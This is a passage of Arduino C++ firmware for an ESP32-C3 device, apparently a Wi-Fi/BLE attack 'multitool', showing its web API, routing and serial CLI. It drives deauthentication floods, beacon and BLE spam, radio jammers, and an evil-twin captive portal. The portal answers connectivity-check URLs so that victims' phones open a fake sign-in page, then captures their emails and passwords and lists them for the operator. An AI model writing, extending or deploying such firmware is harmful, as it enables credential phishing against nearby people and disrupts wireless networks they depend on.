  if (currentMode == MODE_BLE || currentMode == MODE_JAMMER_BLE) {
    stopBleSpam();
  } else {
    Serial.printf("[mode] timed end (%s), restoring AP\n", modeToStr(currentMode));
    startIdleAP();
  }
}

// ---------------------------------------------------------------------------
// HTTP helpers
// ---------------------------------------------------------------------------
static bool requireAdmin() {
  if (!isPortalMode()) return true;
  if (server.authenticate(ADMIN_USER, ADMIN_PASS)) return true;
  server.requestAuthentication(BASIC_AUTH, ADMIN_REALM, "Authentication required");
  return false;
}

static void sendJson(int code, const String &body) {
  server.sendHeader("Cache-Control", "no-store");
  server.send(code, "application/json", body);
}

static void sendError(int code, const String &msg) {
  String j = "{\"ok\":false,\"error\":\"";
  j += jsonEscape(msg);
  j += "\"}";
  sendJson(code, j);
}

static void sendOk() {
  sendJson(200, "{\"ok\":true}");
}

static void serveWebUI() {
  server.sendHeader("Cache-Control", "no-store");
  server.send_P(200, "text/html", WEBUI_HTML);
}

static void servePortal(bool showError) {
  String page = String(PORTAL_HTML);
  page.replace("__SSID__", htmlEscape(portalSsid));
  if (showError) {
    page.replace("__ERROR__", "<div class=\"err\">Unable to sign in. Check your password and try again.</div>");
  } else {
    page.replace("__ERROR__", "");
  }
  server.sendHeader("Cache-Control", "no-store");
  server.send(200, "text/html", page);
}

static int argInt(const char *name, int def) {
  if (!server.hasArg(name)) return def;
  String s = server.arg(name);
  if (s.length() == 0) return def;
  return s.toInt();
}

static int argDuration(int def = 30) {
  int d = argInt("duration", def);
  if (d < 0) d = 0;
  if (d > 3600) d = 3600;
  return d;
}

// ---------------------------------------------------------------------------
// HTTP handlers
// ---------------------------------------------------------------------------
static void handleRoot() {
  if (isPortalMode()) { servePortal(false); return; }
  if (!requireAdmin()) return;
  serveWebUI();
}

static void handleAdmin() {
  if (!requireAdmin()) return;
  serveWebUI();
}

static void handleStatus() {
  if (!requireAdmin()) return;
  String j;
  j.reserve(1024);
  j += "{\"fw\":\"" FW_VERSION_STR "\"";
  j += ",\"mode\":\""; j += modeToStr(currentMode); j += "\"";
  j += ",\"modeId\":"; j += (int)currentMode;
  j += ",\"uptime\":"; j += (unsigned long)(millis() / 1000UL);
  j += ",\"heap\":"; j += (unsigned long)ESP.getFreeHeap();
  j += ",\"ip\":\""; j += WiFi.softAPIP().toString(); j += "\"";
  j += ",\"apSsid\":\""; j += jsonEscape(WiFi.softAPSSID()); j += "\"";
  j += ",\"apSecured\":"; j += currentApSecured ? "true" : "false";
  j += ",\"apClients\":"; j += (int)WiFi.softAPgetStationNum();
  j += ",\"ctrlSsid\":\""; j += jsonEscape(controlApSsid); j += "\"";
  j += ",\"ctrlSecured\":"; j += (controlApPass.length() > 0) ? "true" : "false";

  bool linked = (WiFi.status() == WL_CONNECTED);
  j += ",\"staConnected\":"; j += linked ? "true" : "false";
  j += ",\"staConnecting\":"; j += staConnecting ? "true" : "false";
  j += ",\"staIp\":\""; j += linked ? WiFi.localIP().toString() : String(""); j += "\"";
  j += ",\"staSsid\":\"";
  if (linked) j += jsonEscape(WiFi.SSID());
  else if (staConnecting) j += jsonEscape(staTargetSsid);
  j += "\"";

  bool rep = (currentMode == MODE_REPEATER);
  j += ",\"repeater\":"; j += rep ? "true" : "false";
  j += ",\"repeaterNapt\":"; j += repeaterNapt ? "true" : "false";
  j += ",\"repeaterDns\":\""; j += rep ? repeaterDhcpDns.toString() : String(""); j += "\"";
  j += ",\"repeaterError\":\""; j += jsonEscape(rep ? repeaterError : String("")); j += "\"";

  int txQ = (int)WiFi.getTxPower();
  int txTenths = (txQ * 10) / 4;
  j += ",\"txPower\":"; j += txTenths / 10; j += "."; j += txTenths % 10;

  j += ",\"ble\":"; j += bleActive ? "true" : "false";
  j += ",\"bleMode\":\""; j += blePresetName(blePresetMode); j += "\"";
  j += ",\"bleBursts\":"; j += (unsigned long)bleBursts;
  j += ",\"bleError\":\""; j += jsonEscape(bleError); j += "\"";

  bool jamWifi = (currentMode == MODE_JAMMER_WIFI);
  bool jamBle = (currentMode == MODE_JAMMER_BLE);
  j += ",\"jammerWifi\":"; j += jamWifi ? "true" : "false";
  j += ",\"jammerBle\":"; j += jamBle ? "true" : "false";
  j += ",\"jammerChannel\":"; j += jamWifi ? (int)jammerChannel : 0;
  j += ",\"jammerFrames\":"; j += jamWifi ? (unsigned long)jammerFrames : 0UL;
  j += ",\"jammerBursts\":"; j += jamBle ? (unsigned long)jammerBursts : 0UL;
  j += ",\"jammerError\":\""; j += jsonEscape((jamWifi || jamBle) ? jammerError : String("")); j += "\"";

  j += ",\"portal\":"; j += isPortalMode() ? "true" : "false";
  j += ",\"evil\":"; j += (currentMode == MODE_EVIL) ? "true" : "false";
  j += ",\"portalSsid\":\""; j += jsonEscape(portalSsid); j += "\"";

  j += ",\"scanning\":"; j += scanInProgress ? "true" : "false";
  j += ",\"scanDone\":"; j += scanDone ? "true" : "false";
  j += ",\"scanCount\":"; j += (int)scanCount;

  j += ",\"deauthFrames\":"; j += (unsigned long)deauthFrames;
  j += ",\"deauthClients\":"; j += (int)deauthClientsSeen;
  j += ",\"evilDeauthFrames\":"; j += (unsigned long)evilDeauthFrames;
  j += ",\"beacons\":"; j += (unsigned long)beaconsSent;
  j += ",\"creds\":"; j += (int)credCount;

  int endsIn = 0;
  if (attackEndsAt != 0) {
    int32_t rem = (int32_t)(attackEndsAt - millis());
    endsIn = (rem > 0) ? (int)((rem + 999) / 1000) : 0;
  } else if (currentMode != MODE_IDLE_AP) {
    endsIn = -1;
  }
  j += ",\"attackEndsIn\":"; j += endsIn;
  j += ",\"pending\":"; j += (pending.type != ACT_NONE) ? "true" : "false";
  j += "}";
  sendJson(200, j);
}

static void handleAps() {
  if (!requireAdmin()) return;
  String j;
  j.reserve(2048);
  j += "{\"scanning\":"; j += scanInProgress ? "true" : "false";
  j += ",\"done\":"; j += scanDone ? "true" : "false";
  j += ",\"aps\":[";
  for (int i = 0; i < scanCount; i++) {
    if (i) j += ",";
    char mac[18];
    macToStr(scanResults[i].bssid, mac);
    j += "{\"i\":"; j += i;
    j += ",\"ssid\":\""; j += jsonEscape(scanResults[i].ssid); j += "\"";
    j += ",\"bssid\":\""; j += mac; j += "\"";
    j += ",\"ch\":"; j += (int)scanResults[i].channel;
    j += ",\"rssi\":"; j += (int)scanResults[i].rssi;
    j += ",\"enc\":\""; j += encToStr(scanResults[i].enc); j += "\"";
    j += "}";
  }
  j += "]}";
  sendJson(200, j);
}

static void handleScanStart() {
  if (!requireAdmin()) return;
  if (pendingBusy() || scanInProgress) { sendError(409, "Another action is pending"); return; }
  if (currentMode != MODE_IDLE_AP || bleActive) { sendError(409, "Stop the current activity first"); return; }
  scheduleAction(ACT_SCAN, 500);
  sendOk();
}

static bool canStartWifiAttack() {
  if (pendingBusy()) { sendError(409, "Another action is pending"); return false; }
  if (currentMode != MODE_IDLE_AP || bleActive || scanInProgress) {
    sendError(409, "Stop the current activity first");
    return false;
  }
  return true;
}

static void handleDeauth() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int idx = argInt("idx", -1);
  if (idx < 0 || idx >= scanCount) { sendError(400, "Invalid AP index. Run a scan first."); return; }
  int dur = argDuration(30);
  pending.a = idx;
  pending.b = dur;
  scheduleAction(ACT_DEAUTH, 350);
  sendOk();
}

static void handleDeauthAll() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int dur = argDuration(30);
  pending.b = dur;
  scheduleAction(ACT_DEAUTH_ALL, 350);
  sendOk();
}

static void handleBeacon() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int dur = argDuration(30);
  pending.b = dur;
  pending.s1 = server.hasArg("ssids") ? server.arg("ssids") : String("");
  scheduleAction(ACT_BEACON, 350);
  sendOk();
}

static void handleBle() {
  if (!requireAdmin()) return;
  if (pendingBusy()) { sendError(409, "Another action is pending"); return; }
  if (currentMode != MODE_IDLE_AP || scanInProgress) {
    sendError(409, "Stop the current activity first");
    return;
  }
  int preset = (int)blePresetFromStr(server.hasArg("preset") ? server.arg("preset") : String("all"));
  int dur = argDuration(60);
  pending.a = preset;
  pending.b = dur;
  scheduleAction(ACT_BLE, 250);
  sendOk();
}

static void handleApSettings() {
  if (!requireAdmin()) return;
  String ssid = server.hasArg("ssid") ? server.arg("ssid") : String("");
  ssid.trim();
  if (!validApSsid(ssid)) {
    sendError(400, "AP SSID must be 1-32 characters");
    return;
  }
  String pass = server.hasArg("pass") ? server.arg("pass") : String("");
  if (!validApPass(pass)) {
    sendError(400, "AP password must be empty (open) or 8-63 characters");
    return;
  }
  if (!saveApSettings(ssid, pass)) {
    sendError(500, "Failed to save AP settings");
    return;
  }
  controlApSsid = ssid;
  controlApPass = pass;
  apRefreshAt = millis() + 350;
  Serial.printf("[ap] settings saved: ssid='%s' (%s)\n",
                controlApSsid.c_str(), controlApPass.length() ? "WPA2" : "OPEN");
  sendOk();
}

static void handleJammerWifi() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int ch = argInt("ch", 1);
  if (ch < 1 || ch > 13) { sendError(400, "Channel must be 1-13"); return; }
  int dur = argDuration(30);
  pending.a = JAMMER_KIND_WIFI;
  pending.b = dur;
  pending.c = ch;
  scheduleAction(ACT_JAMMER, 300);
  sendOk();
}

static void handleJammerBle() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int dur = argDuration(60);
  pending.a = JAMMER_KIND_BLE;
  pending.b = dur;
  scheduleAction(ACT_JAMMER, 300);
  sendOk();
}

static void handlePortal() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  String ssid = server.hasArg("ssid") ? server.arg("ssid") : String("Free WiFi");
  ssid.trim();
  if (ssid.length() == 0) ssid = "Free WiFi";
  if (ssid.length() > 32) ssid = ssid.substring(0, 32);
  int ch = argInt("ch", 1);
  if (ch < 1 || ch > 13) ch = 1;
  int dur = argDuration(0);
  pending.s1 = ssid;
  pending.a = ch;
  pending.b = dur;
  scheduleAction(ACT_PORTAL, 350);
  sendOk();
}

static void handleEvil() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  int dur = argDuration(0);
  bool deauth = server.hasArg("deauth") && (server.arg("deauth") == "1" || server.arg("deauth") == "true");
  String manualSsid = server.hasArg("ssid") ? server.arg("ssid") : String("");
  int manualCh = argInt("ch", 1);
  int idx = argInt("idx", -1);
  if (idx < 0 && manualSsid.length() == 0) { sendError(400, "Select an AP first"); return; }
  if (idx >= scanCount) { sendError(400, "Invalid AP index. Run a scan first."); return; }
  pending.a = idx;
  pending.b = dur;
  pending.c = deauth ? 1 : 0;
  pending.s1 = manualSsid;
  pending.d = manualCh;
  scheduleAction(ACT_EVIL, 350);
  sendOk();
}

static void handleStop() {
  if (!requireAdmin()) return;
  if (pending.type == ACT_SCAN || pending.type == ACT_DEAUTH || pending.type == ACT_DEAUTH_ALL ||
      pending.type == ACT_BEACON || pending.type == ACT_BLE || pending.type == ACT_PORTAL ||
      pending.type == ACT_EVIL || pending.type == ACT_REPEATER || pending.type == ACT_JAMMER) {
    pending.type = ACT_NONE;
  }
  scheduleAction(ACT_STOP, 200);
  sendOk();
}

static void handleWifi() {
  if (!requireAdmin()) return;
  if (pendingBusy()) { sendError(409, "Another action is pending"); return; }
  if (currentMode != MODE_IDLE_AP) { sendError(409, "Stop the current activity first"); return; }
  String ssid = server.hasArg("ssid") ? server.arg("ssid") : String("");
  ssid.trim();
  if (ssid.length() == 0) { sendError(400, "SSID required"); return; }
  if (ssid.length() > 32) ssid = ssid.substring(0, 32);
  String pass = server.hasArg("pass") ? server.arg("pass") : String("");
  if (pass.length() > 64) pass = pass.substring(0, 64);
  pending.s1 = ssid;
  pending.s2 = pass;
  scheduleAction(ACT_WIFI, 300);
  sendOk();
}

static void handleRepeater() {
  if (!requireAdmin()) return;
  if (!canStartWifiAttack()) return;
  String upSsid = server.hasArg("ssid") ? server.arg("ssid") : String("");
  upSsid.trim();
  if (upSsid.length() == 0) { sendError(400, "Upstream SSID required"); return; }
  if (upSsid.length() > 32) { sendError(400, "Upstream SSID too long (max 32)"); return; }
  String upPass = server.hasArg("pass") ? server.arg("pass") : String("");
  if (upPass.length() > 64 || (upPass.length() == 64 && !isHex64(upPass))) {
    sendError(400, "Upstream password must be 8-63 characters or 64 hex digits");
    return;
  }
  if (upPass.length() > 0 && upPass.length() < 8) {
    sendError(400, "Upstream password must be empty (open) or at least 8 characters");
    return;
  }
  String apSsid = server.hasArg("apssid") ? server.arg("apssid") : String("");
  apSsid.trim();
  if (apSsid.length() > 32) { sendError(400, "Local AP SSID too long (max 32)"); return; }
  String apPass = server.hasArg("appass") ? server.arg("appass") : String("");
  if (apPass.length() > 63) { sendError(400, "Local AP password too long (max 63)"); return; }
  if (apPass.length() > 0 && apPass.length() < 8) {
    sendError(400, "Local AP password must be empty or at least 8 characters");
    return;
  }
  String bssid = server.hasArg("bssid") ? server.arg("bssid") : String("");
  bssid.trim();
  bssid.toUpperCase();
  uint8_t mac[6] = {0};
  uint8_t ownMac[6] = {0};
  bool haveOwnMac = (esp_wifi_get_mac(WIFI_IF_AP, ownMac) == ESP_OK);
  bool haveBssid = false;
  if (bssid.length()) {
    if (!parseMac(bssid, mac)) {
      sendError(400, "Invalid BSSID (expected AA:BB:CC:DD:EE:FF)");
      return;
    }
    if (mac[0] & 0x01) {
      sendError(400, "Upstream BSSID must be a unicast AP address");
      return;
    }
    if (haveOwnMac && memcmp(mac, ownMac, 6) == 0) {
      sendError(400, "Upstream BSSID is this device's own control AP");
      return;
    }
    haveBssid = true;
  } else {
    int bestRssi = -1000;
    for (int i = 0; i < scanCount; i++) {
      if (scanResults[i].ssid != upSsid) continue;
      if (scanResults[i].bssid[0] & 0x01) continue;
      if (haveOwnMac && memcmp(scanResults[i].bssid, ownMac, 6) == 0) continue;
      if (scanResults[i].rssi > bestRssi) {
        memcpy(mac, scanResults[i].bssid, 6);
        bestRssi = scanResults[i].rssi;
        haveBssid = true;
      }
    }
    if (!haveBssid) {
      sendError(400, "Upstream BSSID unknown. Scan first and select the upstream AP.");
      return;
    }
  }
  if (haveBssid) {
    char macStr[18];
    macToStr(mac, macStr);
    bssid = String(macStr);
  }
  int dur = argDuration(0);
  pending.s1 = upSsid;
  pending.s2 = upPass;
  pending.s3 = apSsid;
  pending.s4 = apPass;
  pending.s5 = bssid;
  pending.b = dur;
  scheduleAction(ACT_REPEATER, 350);
  sendOk();
}

static void handleUnlink() {
  if (!requireAdmin()) return;
  scheduleAction(ACT_UNLINK, 200);
  sendOk();
}

static void handleReboot() {
  if (!requireAdmin()) return;
  scheduleAction(ACT_REBOOT, 400);
  sendOk();
}

static void handleCreds() {
  if (!requireAdmin()) return;
  String j;
  j.reserve(512);
  j += "{\"creds\":[";
  bool first = true;
  for (int i = credCount - 1; i >= 0; i--) {
    if (!first) j += ",";
    first = false;
    j += "{\"t\":\""; j += jsonEscape(creds[i].time); j += "\"";
    j += ",\"s\":\""; j += jsonEscape(creds[i].ssid); j += "\"";
    j += ",\"u\":\""; j += jsonEscape(creds[i].user); j += "\"";
    j += ",\"p\":\""; j += jsonEscape(creds[i].pass); j += "\"";
    j += ",\"ip\":\""; j += jsonEscape(creds[i].ip); j += "\"";
    j += "}";
  }
  j += "]}";
  sendJson(200, j);
}

static void handleCredsClear() {
  if (!requireAdmin()) return;
  credCount = 0;
  sendOk();
}

static void handleProbe() {
  if (!isPortalMode()) { handleNotFound(); return; }
  String uri = server.uri();
  if (uri == "/generate_204" || uri == "/gen_204" || uri == "/ncsi.txt" ||
      uri == "/connecttest.txt" || uri == "/redirect") {
    server.sendHeader("Location", "http://192.168.4.1/", true);
    server.send(302, "text/plain", "");
  } else {
    servePortal(false);
  }
}

static void handlePortalCapture() {
  if (!isPortalMode()) { handleNotFound(); return; }
  String u;
  if (server.hasArg("email")) u = server.arg("email");
  else if (server.hasArg("username")) u = server.arg("username");
  String p;
  if (server.hasArg("password")) p = server.arg("password");
  else if (server.hasArg("pass")) p = server.arg("pass");
  if (u.length() > 64) u = u.substring(0, 64);
  if (p.length() > 64) p = p.substring(0, 64);
  addCred(u, p);
  servePortal(true);
}

static void handleNotFound() {
  String uri = server.uri();
  if (isPortalMode() && server.method() == HTTP_GET &&
      !uri.startsWith("/admin") && !uri.startsWith("/api/") && !uri.startsWith("/update")) {
    servePortal(false);
    return;
  }
  if (uri.startsWith("/api/")) {
    sendError(404, "Unknown endpoint");
    return;
  }
  server.send(404, "text/plain", "Not found");
}

// Flash an uploaded app image into the inactive OTA partition.
static void handleUpdateUpload() {
  HTTPUpload &up = server.upload();
  if (up.status == UPLOAD_FILE_START) {
    updateRejected = false;
    updateSuccess = false;
    updateError = "";
    if (isPortalMode() && !server.authenticate(ADMIN_USER, ADMIN_PASS)) {
      updateRejected = true;
      return;
    }
    if (!up.filename.endsWith(".bin")) {
      updateRejected = true;
      updateError = "Firmware file must end with .bin";
      return;
    }
    if (!Update.begin(UPDATE_SIZE_UNKNOWN)) {
      updateRejected = true;
      updateError = Update.errorString();
      return;
    }
    Serial.printf("[ota] upload start file=%s size=%u\n", up.filename.c_str(), (unsigned)up.totalSize);
  } else if (up.status == UPLOAD_FILE_WRITE) {
    if (updateRejected) return;
    if (Update.write(up.buf, up.currentSize) != up.currentSize) {
      updateRejected = true;
      updateError = Update.errorString();
      Update.abort();
    }
  } else if (up.status == UPLOAD_FILE_END) {
    if (updateRejected) return;
    if (!Update.end(true)) {
      updateRejected = true;
      updateError = Update.errorString();
    } else {
      updateSuccess = true;
      Serial.printf("[ota] upload done bytes=%u\n", (unsigned)up.totalSize);
    }
  } else if (up.status == UPLOAD_FILE_ABORTED) {
    Update.abort();
    updateRejected = true;
    updateError = "Upload aborted";
  }
}

static void handleUpdateFinish() {
  if (updateSuccess) {
    sendJson(200, "{\"ok\":true}");
    rebootAt = millis() + 700;
    return;
  }
  if (updateRejected && updateError.length() == 0 && isPortalMode() &&
      !server.authenticate(ADMIN_USER, ADMIN_PASS)) {
    server.requestAuthentication(BASIC_AUTH, ADMIN_REALM, "Authentication required");
    return;
  }
  sendError(500, updateError.length() ? updateError : "No firmware uploaded");
}

// ---------------------------------------------------------------------------
// Routes
// ---------------------------------------------------------------------------
static void registerRoutes() {
  server.on("/", HTTP_GET, handleRoot);
  server.on("/admin", HTTP_GET, handleAdmin);
  server.on("/admin/", HTTP_GET, handleAdmin);
  server.on("/api/status", HTTP_GET, handleStatus);
  server.on("/api/aps", HTTP_GET, handleAps);
  server.on("/api/scan", HTTP_POST, handleScanStart);
  server.on("/api/deauth", HTTP_POST, handleDeauth);
  server.on("/api/deauthall", HTTP_POST, handleDeauthAll);
  server.on("/api/beacon", HTTP_POST, handleBeacon);
  server.on("/api/ble", HTTP_POST, handleBle);
  server.on("/api/portal", HTTP_POST, handlePortal);
  server.on("/api/evil", HTTP_POST, handleEvil);
  server.on("/api/stop", HTTP_POST, handleStop);
  server.on("/api/apsettings", HTTP_POST, handleApSettings);
  server.on("/api/jammer/wifi", HTTP_POST, handleJammerWifi);
  server.on("/api/jammer/ble", HTTP_POST, handleJammerBle);
  server.on("/api/wifi", HTTP_POST, handleWifi);
  server.on("/api/repeater", HTTP_POST, handleRepeater);
  server.on("/api/unlink", HTTP_POST, handleUnlink);
  server.on("/api/reboot", HTTP_POST, handleReboot);
  server.on("/api/creds", HTTP_GET, handleCreds);
  server.on("/api/creds/clear", HTTP_POST, handleCredsClear);
  server.on("/capture", HTTP_POST, handlePortalCapture);
  server.on("/update", HTTP_POST, handleUpdateFinish, handleUpdateUpload);

  static const char *probePaths[] = {
    "/generate_204", "/gen_204", "/ncsi.txt", "/connecttest.txt", "/redirect",
    "/hotspot-detect.html", "/library/test/success.html", "/success.txt", "/canonical.html"
  };
  for (size_t i = 0; i < sizeof(probePaths) / sizeof(probePaths[0]); i++) {
    server.on(probePaths[i], HTTP_GET, handleProbe);
  }
  server.on("/favicon.ico", HTTP_GET, []() {
    if (isPortalMode() && !requireAdmin()) return;
    server.send(204);
  });
  server.onNotFound(handleNotFound);
}

// ---------------------------------------------------------------------------
// Serial fallback CLI
// ---------------------------------------------------------------------------
static void printStatusSerial() {
  Serial.printf("[status] mode=%s uptime=%lus heap=%u ap='%s' ip=%s sta=%s/%s\n",
                modeToStr(currentMode), (unsigned long)(millis() / 1000UL),
                (unsigned)ESP.getFreeHeap(), WiFi.softAPSSID().c_str(),
                WiFi.softAPIP().toString().c_str(),
                WiFi.status() == WL_CONNECTED ? "linked" : "off",
                WiFi.status() == WL_CONNECTED ? WiFi.localIP().toString().c_str() : "-");
  Serial.printf("[status] scan=%d done=%d ble=%d bursts=%lu deauthFrames=%lu beacons=%lu creds=%d\n",
                scanCount, scanDone ? 1 : 0, bleActive ? 1 : 0, (unsigned long)bleBursts,
                (unsigned long)deauthFrames, (unsigned long)beaconsSent, credCount);
  Serial.printf("[status] ap='%s' (%s) configured='%s' (%s) jamWifi=%lu jamBle=%lu\n",
                WiFi.softAPSSID().c_str(), currentApSecured ? "WPA2" : "OPEN",
                controlApSsid.c_str(), controlApPass.length() ? "WPA2" : "OPEN",
                (unsigned long)jammerFrames, (unsigned long)jammerBursts);
}

static void handleSerialCmd(String cmd) {
  cmd.trim();
  if (cmd == "help") {
    Serial.println(F("commands: status | scan | stop | creds | reboot"));
  } else if (cmd == "status") {
    printStatusSerial();
  } else if (cmd == "scan") {
    if (currentMode == MODE_IDLE_AP && !bleActive && !scanInProgress) {
      pending.type = ACT_SCAN;
      pending.due = millis() + 50;
      Serial.println(F("scan queued"));
    } else {
      Serial.println(F("busy"));
    }
  } else if (cmd == "stop") {
    startIdleAP();
    Serial.println(F("stopped, idle AP restored"));
  } else if (cmd == "creds") {
    for (int i = 0; i < credCount; i++) {
      Serial.printf("[%d] %s ssid='%s' user='%s' pass='%s' ip=%s\n", i,
                    creds[i].time.c_str(), creds[i].ssid.c_str(), creds[i].user.c_str(),
                    creds[i].pass.c_str(), creds[i].ip.c_str());
    }
    if (credCount == 0) Serial.println(F("no credentials captured"));
  } else if (cmd == "reboot") {
    ESP.restart();
  } else if (cmd.length()) {
    Serial.println(F("unknown command; try: help"));
  }
}

static void handleSerial() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      if (serialBuf.length()) {
        handleSerialCmd(serialBuf);
        serialBuf = "";
      }
    } else if (serialBuf.length() < 120) {
      serialBuf += c;
    }
  }
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------
static void loopCurrentMode() {
  switch (currentMode) {
    case MODE_DEAUTH:     runDeauthStep(); break;
    case MODE_DEAUTH_ALL: runDeauthAllStep(); break;
    case MODE_BEACON:     runBeaconStep(); break;
    case MODE_EVIL:       runEvilDeauthStep(); break;
    case MODE_BLE:        loopBleSpam(); break;
    case MODE_REPEATER:   loopRepeater(); break;
    case MODE_JAMMER_WIFI:runJammerWifiStep(); break;
    case MODE_JAMMER_BLE: loopBleJammer(); break;
    default: break;
  }
}

void appSetup() {
  Serial.begin(115200);
  uint32_t t0 = millis();
  while (!Serial && millis() - t0 < 1200) delay(10);
  Serial.println();
  Serial.println(F("=== ESP32-C3 SuperMini MultiTool ==="));
  Serial.println(F("fw " FW_VERSION_STR " - BLE spam, deauth, beacon, portal, evil twin, repeater, jammers, OTA"));

  loadApSettings();
  WiFi.persistent(false);
  WiFi.setHostname("c3-multitool");
  WiFi.setSleep(false);
  WiFi.mode(WIFI_AP);
  startIdleAP();
  registerRoutes();
  server.begin();

  Serial.printf("[web] AP '%s' (%s) http://%s/\n",
                controlApSsid.c_str(), currentApSecured ? "WPA2" : "OPEN",
                WiFi.softAPIP().toString().c_str());
  Serial.printf("[web] portal/evil admin: /admin  user=%s pass=%s\n", ADMIN_USER, ADMIN_PASS);
  Serial.printf("[mem] heap=%u sketchFree=%u\n", (unsigned)ESP.getFreeHeap(), (unsigned)ESP.getFreeSketchSpace());
}

void appLoop() {
  server.handleClient();
  if (isPortalMode()) dnsServer.processNextRequest();
  executePending();
  if (apRefreshAt != 0 && (int32_t)(millis() - apRefreshAt) >= 0) {
    apRefreshAt = 0;
    refreshControlAp();
  }
  if (rebootAt != 0 && (int32_t)(millis() - rebootAt) >= 0) {
    Serial.println(F("[sys] rebooting..."));
    delay(80);
    ESP.restart();
  }
  checkTimedExpiry();
  loopSta();
  loopCurrentMode();
  checkControlAP();
  handleSerial();
  delay(1);
}
